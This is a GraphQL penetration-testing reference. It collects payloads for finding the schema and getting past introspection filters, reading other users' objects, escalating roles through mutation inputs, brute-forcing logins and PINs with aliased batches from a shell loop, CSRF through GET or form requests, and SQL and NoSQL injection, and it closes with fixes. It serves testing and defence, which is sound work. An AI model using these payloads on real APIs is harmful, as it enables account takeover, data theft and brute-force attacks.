---
title: GraphQL — Reference
brand: Graph<span>QL</span>
tagline: GraphQL reference · schemas, objects, mutations and batching
sub: The client writes the question. The server has to decide, field by field, whether to answer
---
A practical reference for testing **GraphQL APIs**. The examples were checked against
graphql-php 15, which follows the reference implementation (graphql-js) closely; other
engines word their errors differently and behave the same. Use only on systems you are
authorized to test.

# Workflow

```
1. Find the endpoint and how it takes a request (POST JSON, GET, a list, a form).
2. Get the schema: introspection, a way around its filter, or the errors.
3. Read it for what the client never uses: fields, arguments, mutations, input fields.
4. For every type that matters, list every path that leads to it. Try them all.
5. For every argument that names an object, try somebody else's object.
6. Mutations: fields of the input object nobody mentioned, ids that are not yours, no old password.
7. Limits: count what the server counts (requests) and what you can send (aliases, lists).
```

# Finding it and talking to it

```
/graphql   /api/graphql   /graphql/v1   /v1/graphql   /query   /gql   /graphiql   /playground

# is it GraphQL? every engine answers this
{"query": "{ __typename }"}                      -> {"data": {"__typename": "Query"}}

# the same request in its other forms
POST  Content-Type: application/json             {"query": "...", "variables": {...}, "operationName": "..."}
POST  a list                                     [{"query": "..."}, {"query": "..."}]
GET   /graphql?query=...&variables=...
POST  application/x-www-form-urlencoded          query=...
```

The queries a site sends are in its JavaScript, next to the path. Read them before anything
else: they show the names, the arguments and how the ids look.

# Introspection {#introspection}

```
# the root types
{ __schema { queryType { name } mutationType { name } } }

# everything that can be asked at the top, with arguments
{ __schema { queryType { fields { name description args { name type { name kind ofType { name } } } } } } }

# every type and its fields
{ __schema { types { name kind fields { name } } } }

# one type
{ __type(name: "User") { fields { name type { name kind ofType { name } } } } }

# what an input object accepts, and the values of an enum
{ __type(name: "RegisterInput") { inputFields { name type { name kind } } } }
{ __type(name: "Role") { enumValues { name } } }
```

Compare the schema with what the client uses. What is in one and not in the other is where
to look: queries no page calls, fields no page shows, mutations with `dev`, `debug`,
`internal` or `admin` in the name, descriptions written for colleagues.

# Fields nobody asked for {#fields}

The page asks for `name`. The type may have `email`, `password`, `token`, `notes`.

```
{ users { id username email password role } }
{ posts { title author { username email role } } }

# several things in one request, each under a name of its own
{ a: users { username } b: me { role } c: posts { title } }
```

# Somebody else's object {#objects}

```
# numbers: look for the gap in what the site lists
{ post(id: 3) { title body private } }
{ a1: post(id: 1) { title } a2: post(id: 2) { title } a3: post(id: 3) { title } }

# global ids are the type and the number in base64: VXNlcjox is User:1
echo VXNlcjox | base64 --decode
printf 'User:2' | base64

# node takes any type, and a fragment picks the fields for each
{ node(id: "VXNlcjoy") { __typename ... on User { username email role } } }
```

Check twice: signed in as somebody else, and not signed in at all.

# The same object through another door {#paths}

Access is checked where somebody remembered to check it: on a field. A type has as many
doors as there are fields that return it.

```
{ user(id: "2") { email } }                                  Not authorized
{ node(id: "VXNlcjoy") { ... on User { email } } }           by its global id
{ posts { author { email } } }                               from a public list
{ me { friends { email } } }                                 from an object of mine
{ search(q: "") { ... on User { email } } }                  from the search
mutation { updateUser(id: "2", input: {}) { email } }        from what a mutation returns
{ station { transmitter { key } } }                          the guarded object, nested in an open one
```

List every field in the schema whose type is the one you want, and try each.

# When the schema is closed {#closed}

A filter in front of the engine reads the request as text, and text can be written in more
than one way.

| Request | Gets past a filter that |
|---|---|
| `{ __type(name: "Query") { fields { name } } }` | blocks `__schema` and forgets `__type` |
| `{ __schema` + newline or comma + `{ ... } }` | looks for `__schema{` |
| `{"query": "{ \u005f\u005fschema { ... } }"}` | reads the body without decoding the JSON |
| `{ ... on Query { __schema { ... } } }` | only looks at the top-level fields |
| the same query by GET, as a form or inside a list | only looks at one kind of request |
| `query a { __typename } query b { __schema { ... } }` with `"operationName": "b"` | only looks at the first operation |

`__typename` is nearly never blocked, and it tells you the name of the type you are standing
on.

# When introspection is really off {#suggestions}

The engine still validates every request against the schema, and its errors still help.

```
{ usr }                    Cannot query field "usr" on type "Query". Did you mean "user" or "users"?
{ user }                   Field "user" argument "id" of type "ID!" is required but not provided.
{ users }                  Field "users" of type "[User!]!" must have a sub selection.
{ users { pasword } }      Cannot query field "pasword" on type "User". Did you mean "password"?
mutation { regster }       Cannot query field "regster" on type "Mutation". Did you mean "register"?
```

A wrong name is corrected when it is close enough to a real one (roughly four letters in
ten may differ). A right name without arguments is answered with its arguments and their
types. A request that fails validation is **not run**: probing mutations this way changes
nothing.

```
# words most APIs have, each a letter short, so that the right ones come back corrected
for w in user users staff admin account me config settings secret secrets debug flag token login register; do ...
```

Feed it the words of the site itself (its pages, its JavaScript) before any generic list.

# Mutations {#mutations}

```
# fields of the input object that the form does not send
mutation { register(input: {username: "zq", password: "...", role: ADMIN}) { id role } }

# somebody else's object, by id
mutation { updateUser(id: "1", input: {email: "me@example.test"}) { id email } }
mutation { updateUser(id: "1", input: {password: "..."}) { id } }

# no old password asked: whoever sends it from the victim's browser owns the account
mutation { changePassword(newPassword: "...") }
```

An enum value is written without quotes. The role worth having is one somebody already has:
look for it in what the API returns (`{ users { role } }`).

# Many in one request {#batching}

A limit on attempts usually counts HTTP requests. GraphQL lets one request carry many
operations.

```
# aliases: the same field, each time under another name
mutation {
  a0000: login(username: "admin", password: "123456") { token }
  a0001: login(username: "admin", password: "admin") { token }
  ...
}

# a list of requests, where the server accepts one
[{"query": "mutation { verify(code: \"0000\") }"}, {"query": "mutation { verify(code: \"0001\") }"}]

# from a shell: ten thousand PINs
Q="mutation { $(for n in $(seq -w 0 9999); do printf 'a%s: verify(code: "%s") { ok } ' "$n" "$n"; done) }"
printf '%s' "$Q" | python3 -c 'import json, sys; print(json.dumps({"query": sys.stdin.read()}))' | curl -s URL -H 'Content-Type: application/json' -d @-
```

The answer has one entry per alias: look for the one that is not like the others. The same
trick multiplies the cost of an expensive field, so measure before sending ten thousand of
anything to a server that is not yours.

# CSRF {#csrf}

A JSON POST cannot be sent from another site without the browser asking first (a preflight).
The other forms of a GraphQL request can.

```
# a mutation in the address: a link, a redirect or location = ... is enough
/graphql?query=mutation{changePassword(newPassword:"...")}

# a form, where the server reads application/x-www-form-urlencoded or text/plain
<form method="post" action="https://target/graphql"><input name="query" value="mutation { ... }"></form>
```

| The session cookie is | A link (GET) carries it | A cross-site form (POST) carries it |
|---|:---:|:---:|
| `SameSite=Lax`, or has no SameSite at all | yes | no |
| `SameSite=None` | yes | yes |
| `SameSite=Strict` | no | no |

Test it without a victim first: send the mutation by GET with no session. An answer such as
"sign in first" means it was run.

# Injection through an argument

An argument ends up somewhere: a SQL query, a MongoDB filter, a file name, a command. GraphQL
only delivers it.

```
{ search(q: "x' OR '1'='1") { title } }
{ user(filter: "{\"username\": {\"$ne\": null}}") { username } }
query($f: JSON) { users(filter: $f) { username } }        with variables {"f": {"role": {"$ne": "x"}}}
```

Variables keep the quoting out of the way, and the usual tools work once the request is
saved to a file with a marker in the argument.

# Reporting and fixing

Report the data that was read or changed and the request that did it, with the account it
was sent from.

- **Authorize in the resolver of the object**, not in the field that happens to return it: every path to a type then gets the same answer.
- Check ownership on every argument that names an object, in queries and in mutations.
- Input objects: list the fields a client may set. A role is never one of them.
- Changing a password or an email asks for the current password.
- Count operations, not requests: limit aliases and the length of lists, and limit by account.
- Mutations only by POST with `application/json`. Queries by GET only if nothing depends on a cookie.
- Turn introspection off in production if the API is not public, and turn the suggestions off with it. Neither is access control.
